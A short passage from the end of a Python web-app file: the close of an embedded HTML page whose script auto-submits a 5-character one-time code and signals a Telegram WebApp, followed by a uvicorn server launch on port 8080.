  try { tg.sendData('done'); } catch (e) {}
}

document.getElementById('otp').addEventListener('input', function() { if (this.value.length === 5) verifyCode(); });
</script>
</body>
</html>"""

if __name__ == "__main__":
    import uvicorn
    uvicorn.run("main:api", host="0.0.0.0", port=8080, log_level="info")
